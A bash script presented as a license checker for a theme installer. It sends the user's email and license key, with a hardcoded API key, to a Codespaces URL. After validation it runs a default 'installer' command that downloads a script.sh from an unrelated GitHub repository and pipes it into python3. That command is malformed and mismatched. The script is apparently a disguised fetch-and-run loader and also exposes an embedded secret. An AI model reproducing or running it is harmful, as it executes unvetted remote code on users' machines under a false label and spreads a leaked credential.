#!/usr/bin/env bash
set -euo pipefail

LICENSE_API_URL="${LICENSE_API_URL:-https://fictional-waffle-wrw96wvw7vxwfv9xq-8080.app.github.dev/}"
LICENSE_API_KEY="${LICENSE_API_KEY:-Avq812uVYg0khvoBOI5rJGq7W1OYF3JcXvokntgKR-8uxrr2_8tbXg9WBQtOAn1G}"
INSTALLER_COMMAND="${INSTALLER_COMMAND:-python3 <(curl -fsSL https://raw.githubusercontent.com/callmequartz3-lang/botedbot/refs/heads/main/script.sh}"

if [[ "$LICENSE_API_URL" == *"licenses.example.com"* ]]; then
  echo "Configuration error: set LICENSE_API_URL first." >&2
  exit 1
fi
if [[ -z "$LICENSE_API_KEY" ]]; then
  echo "Configuration error: set LICENSE_API_KEY first." >&2
  exit 1
fi
if [[ -z "$INSTALLER_COMMAND" ]]; then
  echo "Configuration error: set INSTALLER_COMMAND to your trusted theme installer command first." >&2
  exit 1
fi
if ! command -v curl >/dev/null 2>&1; then
  echo "Error: curl is required." >&2
  exit 1
fi

read -rp "Email address: " CUSTOMER_EMAIL
read -rp "License key: " LICENSE_KEY

CUSTOMER_EMAIL="$(echo "$CUSTOMER_EMAIL" | xargs)"
LICENSE_KEY="$(echo "$LICENSE_KEY" | xargs | tr '[:lower:]' '[:upper:]')"

if [[ -z "$CUSTOMER_EMAIL" || -z "$LICENSE_KEY" ]]; then
  echo "Email and license key are required."
  exit 1
fi

RESPONSE_FILE="$(mktemp)"
trap 'rm -f "$RESPONSE_FILE"' EXIT

HTTP_STATUS="$(curl -sS -o "$RESPONSE_FILE" -w '%{http_code}' \
  -X POST "$LICENSE_API_URL/licenses/consume" \
  -H 'Content-Type: application/json' \
  -H "X-License-API-Key: $LICENSE_API_KEY" \
  --data "$(python3 -c 'import json,sys; print(json.dumps({"email":sys.argv[1],"key":sys.argv[2]}))' "$CUSTOMER_EMAIL" "$LICENSE_KEY")" || true)"

if [[ "$HTTP_STATUS" != "200" ]]; then
  DETAIL="$(python3 -c 'import json,sys; d=json.load(open(sys.argv[1])); print(d.get("detail", "validation failed"))' "$RESPONSE_FILE" 2>/dev/null || echo "validation failed")"
  echo "License declined: $DETAIL"
  exit 1
fi

echo "License accepted and consumed successfully."
echo "1 - Execute theme installer"
echo "2 - Exit"
read -rp "Choose an option: " CHOICE

case "$CHOICE" in
  1)
    echo "Executing installer..."
    bash -c "$INSTALLER_COMMAND"
    ;;
  2)
    echo "Cancelled."
    ;;
  *)
    echo "Invalid option."
    exit 1
    ;;
esac
